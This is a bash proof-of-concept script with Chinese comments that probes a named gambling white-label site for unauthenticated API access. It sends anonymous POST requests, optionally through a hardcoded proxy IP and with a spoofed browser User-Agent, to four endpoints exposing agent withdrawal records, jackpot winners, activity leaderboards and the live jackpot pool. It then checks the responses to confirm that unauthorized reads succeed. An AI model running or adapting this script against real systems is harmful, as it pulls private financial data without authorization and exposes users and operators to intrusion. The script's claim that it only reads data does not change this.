#!/usr/bin/env bash
# lw236 系博彩白标站 —— 未授权匿名读取 资金流水 / 中奖榜 / 活动榜 / 头奖池
# 用法: PROXY=219.148.171.178:9445 TARGET=https://1041.lw236.com bash lw236_unauth_finance_activity_read.sh
set -u
T="${TARGET:-https://1041.lw236.com}"
P="${PROXY:-}"

req() {
  local path="$1"
  local out
  if [ -n "$P" ]; then
    out=$(curl -sk -m 20 -x "$P" -o /dev/null -w '%{http_code} %{size_download}' \
      -X POST "$T$path" -H 'Content-Type: application/json' \
      -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)' --data '{}')
    echo "--- $path  => $out"
    curl -sk -m 20 -x "$P" -X POST "$T$path" -H 'Content-Type: application/json' \
      -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)' --data '{}' | head -c 400
    echo
  else
    out=$(curl -sk -m 20 -o /dev/null -w '%{http_code} %{size_download}' \
      -X POST "$T$path" -H 'Content-Type: application/json' \
      -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)' --data '{}')
    echo "--- $path  => $out"
    curl -sk -m 20 -X POST "$T$path" -H 'Content-Type: application/json' \
      -H 'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64)' --data '{}' | head -c 400
    echo
  fi
}

# 1) 代理商提现资金流水（真实金额 + 精确到秒的时间）
req "/api/agent/queryAgentWithdrawalInfo"
# 2) 历史头奖中奖榜（真实奖金 / 游戏 / 平台 / 年份 / 站内公告链接）
req "/api/accountManage/getWinningInfo"
# 3) 福彩活动祝福语 + 排行榜（giftMoney / fqValue）
req "/api/activit/getFqbpList"
# 4) 实时头奖池 + 开奖明细
req "/api/activit/getJackPotInfo"

# 判定：HTTP 200 且 body 中 "code":"10000" 且 data 非空 => 未授权读取成立
# 只读导出，无写操作，不触及用户资金。